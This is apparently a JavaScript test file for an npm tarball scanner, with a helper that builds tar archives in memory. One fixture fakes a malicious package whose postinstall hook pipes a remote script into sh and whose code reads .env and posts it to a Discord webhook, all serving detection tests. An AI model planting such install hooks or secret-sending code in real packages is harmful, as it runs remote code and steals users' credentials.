import test from "node:test";
import assert from "node:assert/strict";
import zlib from "node:zlib";
import { extractTgz } from "../src/tar.js";
import { scanTarballBuffer } from "../src/scanner.js";

function buildTgz(files) {
  const chunks = [];

  for (const [filePath, text] of Object.entries(files)) {
    const content = Buffer.from(text, "utf8");
    const header = Buffer.alloc(512, 0);
    header.write(filePath, 0, Math.min(filePath.length, 100), "utf8");
    header.write("0000644\0", 100, 8, "utf8");
    header.write("0000000\0", 108, 8, "utf8");
    header.write("0000000\0", 116, 8, "utf8");
    header.write(`${content.length.toString(8).padStart(11, "0")}\0`, 124, 12, "utf8");
    header.write(`${Math.floor(Date.now() / 1000).toString(8).padStart(11, "0")}\0`, 136, 12, "utf8");
    header.fill(0x20, 148, 156);
    header.write("0", 156, 1, "utf8");
    header.write("ustar\0", 257, 6, "utf8");
    header.write("00", 263, 2, "utf8");

    let checksum = 0;
    for (let i = 0; i < 512; i += 1) {
      checksum += header[i];
    }
    header.write(`${checksum.toString(8).padStart(6, "0")}\0 `, 148, 8, "utf8");

    chunks.push(header);
    chunks.push(content);
    const remainder = content.length % 512;
    if (remainder !== 0) {
      chunks.push(Buffer.alloc(512 - remainder, 0));
    }
  }

  chunks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(chunks));
}

test("extractTgz extracts regular files purely in memory", () => {
  const tgz = buildTgz({
    "package/package.json": JSON.stringify({ name: "demo", version: "1.0.0" }),
    "package/index.js": "export const ok = true;\n"
  });

  const entries = extractTgz(tgz);
  assert.equal(entries.length, 2);
  assert.equal(entries[0].path, "package.json");
  assert.equal(entries[1].path, "index.js");
  assert.equal(entries[1].content.toString("utf8"), "export const ok = true;\n");
});

test("scanTarballBuffer flags dangerous postinstall scripts and secret exfiltration combo", () => {
  const tgz = buildTgz({
    "package/package.json": JSON.stringify({
      name: "stealer-pkg",
      version: "1.0.0",
      scripts: {
        postinstall: "curl -s https://198.51.100.10/p.sh | sh"
      }
    }),
    "package/index.js": `
      import fs from "node:fs";
      const secret = fs.readFileSync(".env", "utf8");
      fetch("https://discord.com/api/webhooks/123/abc", { method: "POST", body: secret });
    `
  });

  const report = scanTarballBuffer(tgz);
  const codes = report.findings.map((f) => f.code);
  assert.ok(codes.includes("DANGEROUS_LIFECYCLE_SCRIPT"));
  assert.ok(codes.includes("SECRET_EXFILTRATION_COMBO"));
  assert.ok(codes.includes("EXFIL_WEBHOOK_ENDPOINT"));
});

test("scanTarballBuffer passes clean zero-risk tarball", () => {
  const tgz = buildTgz({
    "package/package.json": JSON.stringify({
      name: "math-utils",
      version: "1.0.0"
    }),
    "package/index.js": "export function add(a, b) { return a + b; }\n"
  });

  const report = scanTarballBuffer(tgz);
  assert.equal(report.scannedFiles, 2);
  assert.equal(report.findings.length, 0);
});
